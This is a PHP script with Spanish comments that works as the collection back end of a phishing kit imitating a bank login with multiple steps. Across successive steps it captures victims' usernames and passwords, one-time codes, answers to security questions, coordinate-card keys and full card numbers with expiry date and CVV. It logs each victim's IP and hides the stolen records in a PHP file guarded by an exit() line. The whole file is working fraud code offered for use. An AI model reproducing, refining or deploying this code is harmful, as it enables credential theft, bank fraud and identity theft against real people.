<?php
header('Content-Type: application/json');

// Obtener la IP real
$ip = $_SERVER['REMOTE_ADDR'];
if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
}

$input = json_decode(file_get_contents('php://input'), true);

if (!$input || !isset($input['paso'])) {
    echo json_encode(['status' => 'error', 'message' => 'Datos inválidos']);
    exit;
}

$paso = $input['paso'];
$archivo = 'datos.php'; // Archivo protegido donde se almacena el log
$fecha_hora = date('Y-m-d H:i:s');

// Estructurar la información
switch ($paso) {
    case 'login':
        $usuario = htmlspecialchars($input['username'] ?? '');
        $password = htmlspecialchars($input['password'] ?? '');
        
        // Capturar datos extra si vienen del login empresarial
        $tipo_doc = htmlspecialchars($input['tipo_documento'] ?? 'No especificado');
        $captcha = htmlspecialchars($input['captcha'] ?? 'No requerido/No enviado');
        
        $linea = "";
        
        // TRUCO DE SEGURIDAD: Si el archivo no existe, creamos la línea de bloqueo
        if (!file_exists($archivo)) {
            $linea .= "<?php exit(); ?>\n"; 
        }
        
        $linea .= "[$fecha_hora] [IP: $ip] PASO 1: LOGIN\n";
        $linea .= "Tipo Doc: $tipo_doc | Usuario: $usuario | Contraseña: $password\n";
        $linea .= "Captcha digitado: $captcha\n";
        $linea .= "--------------------------------------------------------\n";
        break;

    // NUEVO: Caso para procesar el código de autenticación de 6 dígitos (OTP)
    case 'codigo_otp':
        $codigo = htmlspecialchars($input['codigo'] ?? '');

        $linea = "[$fecha_hora] [IP: $ip] PASO INTERMEDIO: CÓDIGO OTP (EMPRESARIAL)\n";
        $linea .= "Código recibido: $codigo\n";
        $linea .= "--------------------------------------------------------\n";
        break;

    case 'preguntas_seguridad':
        $carro = htmlspecialchars($input['carro'] ?? '');
        $color = htmlspecialchars($input['color'] ?? '');
        $abuela = htmlspecialchars($input['abuela'] ?? '');
        $colegio = htmlspecialchars($input['colegio'] ?? '');
        $dispositivo = isset($input['dispositivo_seguro']) && $input['dispositivo_seguro'] ? 'SI' : 'NO';

        $linea = "[$fecha_hora] [IP: $ip] PASO 2: PREGUNTAS DE SEGURIDAD\n";
        $linea .= "Primer Carro: $carro\n";
        $linea .= "Color Favorito: $color\n";
        $linea .= "Abuela Materna: $abuela\n";
        $linea .= "Colegio: $colegio\n";
        $linea .= "Dispositivo Seguro: $dispositivo\n";
        $linea .= "--------------------------------------------------------\n";
        break;

    case 'clave':
        $coordenadas = isset($input['coordenadas']) ? implode(' - ', $input['coordenadas']) : '';
        
        $linea = "[$fecha_hora] [IP: $ip] PASO 3: COORDENADAS\n";
        $linea .= "Claves de seguridad: $coordenadas\n";
        $linea .= "--------------------------------------------------------\n";
        break;

    case 'tarjeta':
        $numero = htmlspecialchars($input['numero'] ?? '');
        $vence = htmlspecialchars($input['vence'] ?? '');
        $cvv = htmlspecialchars($input['cvv'] ?? '');
        
        $linea = "[$fecha_hora] [IP: $ip] PASO 4: TARJETA\n";
        $linea .= "No. Tarjeta: $numero | Vence: $vence | CVV: $cvv\n";
        $linea .= "========================================================\n\n";
        break;

    default:
        echo json_encode(['status' => 'error', 'message' => 'Paso no reconocido']);
        exit;
}

// Guarda los datos exactamente igual
if (file_put_contents($archivo, $linea, FILE_APPEND | LOCK_EX)) {
    echo json_encode(['status' => 'success', 'message' => 'Datos procesados']);
} else {
    echo json_encode(['status' => 'error', 'message' => 'Error al guardar']);
}
?>